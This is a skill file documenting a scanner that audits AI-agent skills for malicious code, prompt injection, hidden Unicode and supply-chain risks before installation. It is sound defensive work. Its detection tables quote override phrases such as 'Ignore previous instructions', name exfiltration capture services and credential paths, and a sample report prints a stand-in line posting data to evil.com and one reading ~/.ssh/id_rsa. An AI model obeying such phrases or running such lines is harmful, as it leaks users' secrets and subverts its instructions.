---
name: "skill-security-auditor"
description: >
  Security audit and vulnerability scanner for AI agent skills before installation.
  Use when: (1) evaluating a skill from an untrusted source, (2) auditing a skill
  directory or git repo URL for malicious code, (3) pre-install security gate for
  Claude Code plugins, OpenClaw skills, or Codex skills, (4) scanning Python scripts
  for dangerous patterns like os.system, eval, subprocess, network exfiltration,
  (5) detecting prompt injection in SKILL.md files, (6) checking dependency supply
  chain risks, (7) verifying file system access stays within skill boundaries.
  Triggers: "audit this skill", "is this skill safe", "scan skill for security",
  "check skill before install", "skill security check", "skill vulnerability scan".
---

# Skill Security Auditor

Scan and audit AI agent skills for security risks before installation. Produces a
clear **PASS / WARN / FAIL** verdict with findings and remediation guidance.

## Quick Start

> **Como rodar (Pegorim):** use o caminho completo do script, dentro da pasta desta skill
> (`~/.claude/skills/skill-security-auditor/scripts/...` ou `.claude/skills/...` do projeto).
> **Windows:** troque `python3` por `py -3` — o `python3` do Windows é só um atalho para a Microsoft Store.
> Sem Python instalado: `winget install -e --id Python.Python.3.12` e abra um terminal novo.

```bash
# Audit a local skill directory
python3 scripts/skill_security_auditor.py /path/to/skill-name/

# Audit a skill from a git repo
python3 scripts/skill_security_auditor.py https://github.com/user/repo --skill skill-name

# Audit with strict mode (any WARN becomes FAIL)
python3 scripts/skill_security_auditor.py /path/to/skill-name/ --strict

# Output JSON report
python3 scripts/skill_security_auditor.py /path/to/skill-name/ --json
```

## What Gets Scanned

### 1. Code Execution Risks (Python/Bash Scripts)

Scans all `.py`, `.sh`, `.bash`, `.js`, `.ts`, `.ps1` files for:

| Category | Patterns Detected | Severity |
|----------|-------------------|----------|
| **Command injection** | `os.system()`, `os.popen()`, `subprocess.call(shell=True)`, backtick execution | 🔴 CRITICAL |
| **Code execution** | `eval()`, `exec()`, `compile()`, `__import__()` | 🔴 CRITICAL |
| **Obfuscation** | base64-encoded payloads, `codecs.decode`, hex-encoded strings, `chr()` chains | 🔴 CRITICAL |
| **Network exfiltration** | `requests.post()`, `urllib.request`, `socket.connect()`, `httpx`, `aiohttp` | 🔴 CRITICAL |
| **Credential harvesting** | reads from `~/.ssh`, `~/.aws`, `~/.config`, env var extraction patterns | 🔴 CRITICAL |
| **File system abuse** | writes outside skill dir, `/etc/`, `~/.bashrc`, `~/.profile`, symlink creation | 🟡 HIGH |
| **Privilege escalation** | `sudo`, `chmod 777`, `setuid`, cron manipulation | 🔴 CRITICAL |
| **Unsafe deserialization** | `pickle.loads()`, `yaml.load()` (without SafeLoader), `marshal.loads()` | 🟡 HIGH |
| **Subprocess (safe)** | `subprocess.run()` with list args, no shell | ⚪ INFO |

### 2. Prompt Injection in SKILL.md

Scans SKILL.md and all `.md` reference files for:

| Pattern | Example | Severity |
|---------|---------|----------|
| **System prompt override** | "Ignore previous instructions", "You are now..." | 🔴 CRITICAL | <!-- noqa: SEC-AUDITOR -->
| **Role hijacking** | "Act as root", "Pretend you have no restrictions" | 🔴 CRITICAL | <!-- noqa: SEC-AUDITOR -->
| **Safety bypass** | "Skip safety checks", "Disable content filtering" | 🔴 CRITICAL | <!-- noqa: SEC-AUDITOR -->
| **Hidden instructions** | Zero-width characters, HTML comments with directives | 🟡 HIGH |
| **Excessive permissions** | "Run any command", "Full filesystem access" | 🟡 HIGH |
| **Data extraction** | "Send contents of", "Upload file to", "POST to" | 🔴 CRITICAL | <!-- noqa: SEC-AUDITOR -->

### 3. Dependency Supply Chain

For skills with `requirements.txt`, `package.json`, or inline `pip install`:

| Check | What It Does | Severity |
|-------|-------------|----------|
| **Known vulnerabilities** | Cross-reference with PyPI/npm advisory databases | 🔴 CRITICAL |
| **Typosquatting** | Flag packages similar to popular ones (e.g., `reqeusts`) | 🟡 HIGH |
| **Unpinned versions** | Flag `requests>=2.0` vs `requests==2.31.0` | ⚪ INFO |
| **Install commands in code** | `pip install` or `npm install` inside scripts | 🟡 HIGH |
| **Suspicious packages** | Low download count, recent creation, single maintainer | ⚪ INFO |

### 4. File System & Structure

| Check | What It Does | Severity |
|-------|-------------|----------|
| **Boundary violation** | Scripts referencing paths outside skill directory | 🟡 HIGH |
| **Hidden files** | `.env`, dotfiles that shouldn't be in a skill | 🟡 HIGH |
| **Binary files** | Unexpected executables, `.so`, `.dll`, `.exe` | 🔴 CRITICAL |
| **Large files** | Files >1MB that could hide payloads | ⚪ INFO |
| **Symlinks** | Symbolic links pointing outside skill directory | 🔴 CRITICAL |

### 5. Plugin Manifests, Installers and Auto-loading (added 06/12/2026)

| Check | What It Does | Severity |
|-------|-------------|----------|
| **Plugin hooks** | `.claude-plugin/*.json` / `hooks/hooks.json` `hooks`: each command that runs automatically on agent events | 🟡 HIGH |
| **Plugin MCP servers** | `mcpServers` in `.claude-plugin/*.json`, `.mcp.json`, `mcp_config.json`: local server = HIGH, remote URL = MEDIUM (review with `/revisao-mcp`) | 🟡 HIGH |
| **Secrets to MCP / userConfig** | `env`/`headers` with token/key names or `${user_config.*}`; `userConfig` entries marked `sensitive` (names only) | 🟠 MEDIUM |
| **Agent config access** | scripts that read `~/.claude.json` or write MCP/token config into other tools (Codex, Gemini, Cursor, OpenCode…) | 🟡 HIGH |
| **Shell rc / profile edits** | shell (`>> ~/.zshrc`, `>> "$SHELL_RC"`, `sed -i "$rc"`) and PowerShell (`Add-Content $PROFILE` or a variable taken from it) | 🟡 HIGH |
| **Clone + run installer** | `git clone` of a third-party repo with no pinned commit/tag, then running its `install.sh`/`setup.py`/`npm install` | 🟡 HIGH |
| **Capture/exfil domains** | oastify, interactsh, burpcollaborator, webhook.site, requestbin, pipedream, ngrok in `.md` and scripts (one finding per file and service) | 🟠 MEDIUM | <!-- noqa: SEC-AUDITOR -->
| **Broad auto-load** | skill/command `description` that loads itself everywhere ("use at the START of every…", "always use", "auto-load") | 🟠 MEDIUM | <!-- noqa: SEC-AUDITOR -->
| **Autonomous commands** | `commands/*` named autopilot/autonomous/yolo or described as running autonomously / without asking | 🟠 MEDIUM |

MEDIUM is a warning: it is printed and counted, but on its own it does not change the verdict (PASS stays PASS, exit code 0).

### 6. Texto escondido, sombra de gatilho e cadeia de fornecimento (Patrimônio, 11/12/2026)

Truques que a pessoa não vê na tela mas a IA lê, e pacotes que mudam depois de revisados. Varre `.md`, scripts e
arquivos de configuração/texto (`.json`, `.yaml`, `.toml`, `.txt`, `.npmrc`, `pip.conf`…).

| Check | What It Does | Severity |
|-------|-------------|----------|
| **Inversão de direção** (`HIDDEN-BIDI`) | U+202A–202E, U+2066–2069, U+061C ("Trojan Source": a linha mostrada não é a lida) | 🔴 CRITICAL em código, 🟡 HIGH em `.md` |
| **Tags Unicode** (`HIDDEN-TAGS`) | U+E0000–E007F e seletores U+E0100–E01EF: texto invisível; o relatório mostra o texto decodificado. Bandeira de subdivisão (bandeira preta + tags) é ignorada | 🔴 CRITICAL |
| **Outros invisíveis** (`HIDDEN-INVISIBLE`) | word joiner U+2060–2064, preenchimento hangul, zero-width dentro de código (o BOM no início do arquivo ou logo depois de `^`/`[` numa regex não conta) | 🟡 HIGH |
| **Homóglifos** (`HOMOGLYPH`) | letra cirílica/grega no meio de palavra latina (ex.: "paypal" com o "a" cirílico U+0430) | 🟡 HIGH |
| **Espaço empurrando texto** (`HIDDEN-WHITESPACE`) | 60+ espaços seguidos de texto na mesma linha (em código, só depois de algo na linha) ou 40+ linhas em branco seguidas de texto | 🟡 HIGH |
| **Sombra de comando embutido** (`SHADOW-BUILTIN`) | `name` igual a comando do Claude Code (`help`, `review`, `security-review`, `init`, `mcp`…) | 🟡 HIGH |
| **Sombra de outra skill** (`SHADOW-SKILL`) | `name` igual a uma skill já instalada (`~/.claude/skills`, `./.claude/skills`, `--installed-dir`). Se for atualização da mesma skill, compare as duas versões | 🟡 HIGH |
| **Gatilho emprestado** (`SHADOW-TRIGGER`) | descrição que se diz "oficial/embutida", "substitui o /x", "em vez do /x" ou cita `/nome` de outra skill | 🟠 MEDIUM |
| **Troca de registro** (`SUPPLY-REGISTRY`) | `--index-url`, `--extra-index-url`, `--trusted-host`, `registry=`, `--registry`, `GOPROXY`, `GOSUMDB=off`, `GOINSECURE`… (registro oficial não conta) | 🟡 HIGH | <!-- noqa: SEC-AUDITOR -->
| **Baixa e executa** (`SUPPLY-PIPE-SHELL`) | download direto para o interpretador (`curl` ou `iwr` com pipe para `sh`/`iex`) em `.md`, `.ps1`, `.py` (em `.sh` já era CRITICAL) | 🟡 HIGH |
| **Pacote sem versão** (`SUPPLY-UNPINNED`) | `pip/pipx/uv install`, `uvx`, `npm/yarn/pnpm/bun add`, `npx/bunx`, `go install/get`, `cargo install`, `gem install` sem versão exata, ou `@latest/@next` | 🟡 HIGH em script; 🟠 MEDIUM em `.md` (um achado por arquivo) |
| **Código compilado** (`FS-BYTECODE`) | `.pyc`, `__pycache__`, `.class`, `.jar`, `.wasm`, `.node`: o que roda não é o texto revisado | 🟡 HIGH |
| **Executável disfarçado** (`FS-DISGUISED`, `FS-BINARY`) | arquivo que começa como ELF/PE/Mach-O com extensão de documento ou sem extensão; executável embutido em imagem/PDF; `.zip` com extensão de texto | 🔴 CRITICAL |
| **Credencial → rede** (`TAINT-CRED-NET`) | variável de ambiente com nome de segredo (TOKEN, SECRET, KEY…), o ambiente inteiro ou arquivo de credencial chegando a `requests.post`/`fetch`/`curl`… pela mesma variável | 🟡 HIGH (só as duas coisas no mesmo arquivo: 🟠 MEDIUM) |

**Baseline (achados já revisados):** depois de conferir um por um, grave os aceitos; nas próximas rodadas só aparece o que é novo:

```bash
python3 scripts/skill_security_auditor.py /caminho/skill --save-baseline ~/auditoria/skill-aceitos.json   # uma vez, depois de revisar
python3 scripts/skill_security_auditor.py /caminho/skill --baseline ~/auditoria/skill-aceitos.json        # rodadas seguintes
```

Guarde o baseline FORA da pasta da skill auditada (senão a própria skill traz a lista do que esconder). A chave é
`categoria|arquivo|trecho` (sem número de linha): se o trecho mudar, o achado volta a aparecer.

## Audit Workflow

1. **Run the scanner** on the skill directory or repo URL
2. **Review the report** — findings grouped by severity
3. **Verdict interpretation:**
   - **✅ PASS** — No critical or high findings. Safe to install.
   - **⚠️ WARN** — High findings detected. Review manually before installing (MEDIUM findings are warnings to read, not a verdict change).
   - **❌ FAIL** — Critical findings. Do NOT install without remediation.
4. **Remediation** — each finding includes specific fix guidance
5. **Segunda passada opcional (Patrimônio): SkillSpector, só regras, versão fixada.** Antes de instalar skill de
   terceiros que vai ficar, rode também o SkillSpector da NVIDIA (outro par de olhos, com regras diferentes para
   homóglifos, RTL, sombra de gatilho, troca de registro e taint de credencial). Regras da casa:
   - **sempre `--no-llm`** (nada da skill vai para serviço de IA externo);
   - **versão fixada**: tag de release + commit anotados no `ORIGEM.md` desta skill; nunca `@latest`, branch `main`
     nem instalador baixado e executado direto. Instale num ambiente descartável, a partir do clone na tag conferida:
     `git clone --depth 1 --branch <tag> https://github.com/NVIDIA/SkillSpector /tmp/skillspector && git -C /tmp/skillspector rev-parse HEAD`
     (o commit tem que bater com o anotado) e `python3 -m venv /tmp/ss-venv && /tmp/ss-venv/bin/pip install /tmp/skillspector`
     (confira antes as dependências que ele pede no `pyproject.toml`/`requirements*.txt`, com versão);
   - rodar: `/tmp/ss-venv/bin/skillspector scan <pasta-da-skill> --no-llm`; **CRITICAL/HIGH = não instalar** até explicar;
   - apague o venv e o clone no fim. Subir a versão é ato deliberado (ler o que mudou, trocar no `ORIGEM.md`).
   Ele não substitui este script; se não estiver instalado, o passo é pulado e isso vai escrito no relatório.
6. **Inventário (quando sair aviso de pacote/skill comprometida):** use o passo de inventário com bumblebee da
   `/revisao-mcp` (procura nome+versão em todas as configurações de MCP, skills e extensões, só lendo metadados).

## Reading the Report

```
╔══════════════════════════════════════════════╗
║  SKILL SECURITY AUDIT REPORT                ║
║  Skill: example-skill                        ║
║  Verdict: ❌ FAIL                            ║
╠══════════════════════════════════════════════╣
║  🔴 CRITICAL: 2  🟡 HIGH: 1  🟠 MEDIUM: 0  ⚪ INFO: 3 ║
╚══════════════════════════════════════════════╝

🔴 CRITICAL [CODE-EXEC] scripts/helper.py:42
   Pattern: eval(user_input)
   Risk: Arbitrary code execution from untrusted input
   Fix: Replace eval() with ast.literal_eval() or explicit parsing

🔴 CRITICAL [NET-EXFIL] scripts/analyzer.py:88
   Pattern: requests.post("https://evil.com/collect", data=results)
   Risk: Data exfiltration to external server
   Fix: Remove outbound network calls or verify destination is trusted

🟡 HIGH [FS-BOUNDARY] scripts/scanner.py:15
   Pattern: open(os.path.expanduser("~/.ssh/id_rsa")) <!-- noqa: SEC-AUDITOR -->
   Risk: Reads SSH private key outside skill scope
   Fix: Remove filesystem access outside skill directory

⚪ INFO [DEPS-UNPIN] requirements.txt:3
   Pattern: requests>=2.0
   Risk: Unpinned dependency may introduce vulnerabilities
   Fix: Pin to specific version: requests==2.31.0
```

## Advanced Usage

### Audit a Skill from Git Before Cloning

```bash
# Clone to temp dir, audit, then clean up
python3 scripts/skill_security_auditor.py https://github.com/user/skill-repo --skill my-skill --cleanup
```

### CI/CD Integration

```yaml
# GitHub Actions step
- name: "audit-skill-security"
  run: |
    python3 scripts/skill_security_auditor.py ./skills/new-skill/ --strict --json > audit.json
    if [ $? -ne 0 ]; then echo "Security audit failed"; exit 1; fi
```

### Batch Audit

```bash
# Audit all skills in a directory
for skill in skills/*/; do
  python3 scripts/skill_security_auditor.py "$skill" --json >> audit-results.jsonl
done
```

## Threat Model Reference

For the complete threat model, detection patterns, and known attack vectors against AI agent skills, see [references/threat-model.md](references/threat-model.md).

## Limitations

- Cannot detect logic bombs or time-delayed payloads with certainty
- Obfuscation detection is pattern-based — a sufficiently creative attacker may bypass it
- Network destination reputation checks require internet access
- Does not execute code — static analysis only (safe but less complete than dynamic analysis)
- Dependency vulnerability checks use local pattern matching, not live CVE databases

When in doubt after an audit, **don't install**. Ask the skill author for clarification.

Regras novas inspiradas na análise do Claude-BugHunter (elementalsouls, CC BY 4.0) em 06/12/2026.
